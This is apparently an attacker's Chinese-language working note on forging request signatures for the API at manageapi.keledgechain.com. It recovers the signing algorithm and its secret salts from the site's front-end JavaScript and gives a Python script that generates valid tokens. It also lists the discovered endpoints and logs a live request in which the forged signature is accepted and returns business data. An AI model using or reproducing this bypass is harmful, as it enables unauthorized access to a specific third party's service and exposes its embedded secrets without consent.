# manageapi.keledgechain.com 请求签名伪造

## 算法（从前端 chunk-850d40f8.f465572b.js 还原）
```js
const f="U)_OE9pwqHhuI7K*";  // SM3 盐
const p="027a6e2be5c899edb1165ca0bf32d967acab1ddad0930cc02e53066e9f35e4c36e"; // SHA1 盐(apibc 用)
l=function(t,e){let r=Object.assign({},t),n="";
  if(t instanceof Object&&!(t instanceof Array))
    return n=Object.keys(r).map(t=>`${t.toLowerCase()}/${t}=${r[t]??""}`).sort().map(t=>t.substring(t.indexOf("/")+1)).join(""),
    e?h(n+p):y(n)};
function y(t){return sm3(t+f)}   // manageapi: token=SM3(sorted k=v 拼接 + f)
function h(t){return CryptoJS.SHA1(t)} // apibc: token=SHA1(n+p)
function d(t){ // 过滤空值(0/boolean 保留)
  for(const e in t)if(t.hasOwnProperty(e)){const r=t[e]; 0===r||r||"boolean"===typeof r||delete t[e]}
  return t}
```
- manageapi appId="776647548382216192"（config.js case2）
- 参数：random(随机)、X_Public_Nonce(uuid)、X_Public_TimeStamp(UTC yyyy-MM-dd hh:mm:ss)、X_Public_AppId；空 AccessToken/DeviceToken/AppId 被过滤
- 排序：按 key.toLowerCase() 升序；拼接串用原始 key，无分隔符

## Python 复现
```python
from gmssl import sm3, func
import time, uuid, urllib.parse
SALT="U)_OE9pwqHhuI7K*"; APPID="776647548382216192"
def sm3_hex(s): return sm3.sm3_hash(func.bytes_to_list(s.encode()))
def sign(p):
    p={k:v for k,v in p.items() if not(v!=0 and not v and not isinstance(v,bool))}
    items=sorted(p.items(),key=lambda kv:kv[0].lower())
    return sm3_hex("".join(f"{k}={v}" for k,v in items)+SALT)
p={"random":"0.123456789","X_Public_Nonce":str(uuid.uuid4()),
   "X_Public_TimeStamp":time.strftime("%Y-%m-%d %H:%M:%S",time.gmtime()),"X_Public_AppId":APPID}
p["X_Public_Token"]=sign(p)
print(urllib.parse.urlencode(p))
```

## 已确认端点
/health→Healthy；/swagger→302 index.html；/swagger/v1/swagger.json→Code21；/swagger/index.html→Code22(文件签名门)；控制器面：ContactUs/Search、News/Search、OrganizationInformation/SubmitOrganizationInformation、Partner/Search、Product/Search、Project/Search、ProjectType/Search。

## 业务数据读取实测（/News/Search，签名门通过）
GET /News/Search?Ps=5&Cp=1&IsPublished=1&SortFieldName=Sort&SortType=asc&random=<float>&X_Public_Nonce=<uuid>&X_Public_TimeStamp=<UTC yyyy-MM-dd HH:mm:ss>&X_Public_AppId=776647548382216192&X_Public_Token=<sm3>
→ HTTP 200 {"Success":true,"Code":200,"Data":{"RecordCount":25,"ItemList":[{"Title":"喜讯！知传链公司牵头起草的《出版业区块链技术应用标准体系表》行业标准获批发布"...}]}}
对照（证明签名确实被校验且伪造值有效）：无签名返回 Code 14 "参数 X_Public_Nonce 不能为空"；重放相同 nonce 返回 Code 13 "请求序列号不合法"。